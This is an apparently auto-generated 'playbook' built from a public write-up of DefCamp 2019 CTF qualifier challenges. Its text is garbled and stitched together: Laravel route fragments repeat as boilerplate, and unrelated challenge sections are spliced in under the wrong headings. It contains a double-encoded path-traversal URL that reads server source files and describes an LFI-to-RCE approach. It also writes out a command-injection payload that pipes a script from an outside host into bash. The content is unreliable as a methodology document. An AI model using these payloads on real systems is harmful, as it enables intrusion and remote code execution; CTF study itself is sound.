# Downloader v1

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4CBBCAD53E7743F7`
> Repository: balsn/ctf_writeup
> Original path: 20190907-defcampctfqual/README.md
> Source: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20190907-defcampctfqual/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `lfi`
**Platform:** 20190907 Defcampctfqual
**Difficulty:** 

## Description

Specify an URL to download php if ($out): ? php endif;? php /* <REDACTED_FLAG> */ ? php /* / Route::get('/', function () { return view('welcome'); }); Auth::routes(); Route::get('/home', 'HomeController@index')- name('home'); Route::get('/album/{path}', 'HomeController@album')->name('album')->where('path', '.*'); Route::get('/download/{path}', 'HomeController@download')->name('download')->where('path', '.*'); Route::post('/auto-logout', 'HomeController@auto_logout')->name('auto-logout'); php namespace App\Http\Controllers; use Illuminate\Http\Request; use Auth; class HomeController extends Controller { / Create a new controller instance.

## Concept

Specify an URL to download php if ($out): ? php endif;? php /* <REDACTED_FLAG> */ ? php /* / Route::get('/', function () { return view('welcome'); }); Auth::routes(); Route::get('/home', 'HomeController@index')- name('home'); Route::get('/album/{path}', 'HomeController@album')->name('album')->where('path', '.*'); Route::get('/download/{path}', 'HomeController@download')->name('download')->where('path', '.*'); Route::post('/auto-logout', 'HomeController@auto_logout')->name('auto-logout'); php namespace App\Http\Controllers; use Illuminate\Http\Request; use Auth; class HomeController extends Controller { / Create a new controller instance.

## Objective

Reproduce the documented solution for Downloader v1 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- File downloader v1
- File downloader v1 (command 2)
- File downloader v1 (command 3)

## Tools

curl, python, pwntools, file

## Phases

### analysis: File downloader v1

Specify an URL to download php if ($out): ? php endif;? php /* <REDACTED_FLAG> */ ? php /* / Route::get('/', function () { return view('welcome'); }); Auth::routes(); Route::get('/home', 'HomeController@index')- name('home'); Route::get('/album/{path}', 'HomeController@album')->name('album')->where('path', '.*'); Route::get('/download/{path}', 'HomeController@download')->name('download')->where('path', '.*'); Route::post('/auto-logout', 'Hom

Documented artifact:
### imgur

In this challenge, you can set your avatar from imgur.com.

It will download the image from imgur.com and put it into `profiles/xxxxx.jpg`.

And there is a LFI vulnerability: `?page=xxxxx`

So our target is to put malicious php code into image, then use LFI include it to RCE.

`<REDACTED_FLAG>`

### online-album

In this challenge, the `/download/` path looks so weird.

e.g. Visiting `/download/index.php` will show the php source code.

After fuzzing, I found path traversal vulnerability: `https://online-album.dctfq19.def.camp/download/%252e%252e%252fcomposer.json`

So we can read any php source code now:

`/download/%252e%252e%252froutes/web.php`

**Expected:** read the `flag.php`:
...
Let's read the HomeController: `/download/%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f/var/www/html/app/Http/Controllers/HomeController.php`
...
## PwnRev
### get-access
There was an format string vulnerability in the username. I used `%p` to dump the stack, and I found a string from `%30$p`. It's the password for this challenge.
...
### secret

Just use format string to leak `canary` and `libc base`; then use buffer overflow to write retrun address as one gadget.

### analysis: File downloader v1 (command 2)

Specify an URL to download php if ($out): ? php endif;? php /* <REDACTED_FLAG> */ ? php /* / Route::get('/', function () { return view('welcome'); }); Auth::routes(); Route::get('/home', 'HomeController@index')- name('home'); Route::get('/album/{path}', 'HomeController@album')->name('album')->where('path', '.*'); Route::get('/download/{path}', 'HomeController@download')->name('download')->where('path', '.*'); Route::post('/auto-logout', 'Hom

Documented artifact:
There is a obvious Command Injection vulnerability in the `auto_logout()` function.

We can insert `";curl kaibro.tw|bash;"` into `logout_token`, then get RCE.

`<REDACTED_FLAG>`

## Misc

### numbers

This challenge is a classic nim game. First, build a nim game state table. Then, we are done. Notice that the timeout limit is very strict. So I rent a GCP server in switzerland in order to solve it.

**Expected:** read the `flag.php`:
...
Let's read the HomeController: `/download/%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f/var/www/html/app/Http/Controllers/HomeController.php`
...
## PwnRev
### get-access
There was an format string vulnerability in the username. I used `%p` to dump the stack, and I found a string from `%30$p`. It's the password for this challenge.
...
### secret

Just use format string to leak `canary` and `libc base`; then use buffer overflow to write retrun address as one gadget.

### analysis: File downloader v1 (command 3)

Specify an URL to download php if ($out): ? php endif;? php /* <REDACTED_FLAG> */ ? php /* / Route::get('/', function () { return view('welcome'); }); Auth::routes(); Route::get('/home', 'HomeController@index')- name('home'); Route::get('/album/{path}', 'HomeController@album')->name('album')->where('path', '.*'); Route::get('/download/{path}', 'HomeController@download')->name('download')->where('path', '.*'); Route::post('/auto-logout', 'Hom

Documented artifact:
### Eye Of The Tiger
We found the solution to this challenge at the last 20 minutes, and it's too late to solve it. QQ

This challenge is a tutorial video. We found that there was a adblock [chrome extension](https://github.com/gorhill/uBlock) installed on the author's computer, and it added a number continuously. 

We noticed that this number only added either 1 or 2. We recorded the amount of change and converted them to 0 and 1. Then, we converted each 8 bits to an ascii character. The final result is the flag.

**Expected:** read the `flag.php`:
...
Let's read the HomeController: `/download/%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f/var/www/html/app/Http/Controllers/HomeController.php`
...
## PwnRev
### get-access
There was an format string vulnerability in the username. I used `%p` to dump the stack, and I found a string from `%30$p`. It's the password for this challenge.
...
### secret

Just use format string to leak `canary` and `libc base`; then use buffer overflow to write retrun address as one gadget.

## Source

- Repository: `balsn/ctf_writeup`
- Path: `20190907-defcampctfqual/README.md`
- Commit: `f9d99dc0f446376cb8a4882d09d80a37c8fa79cf`
- URL: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20190907-defcampctfqual/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
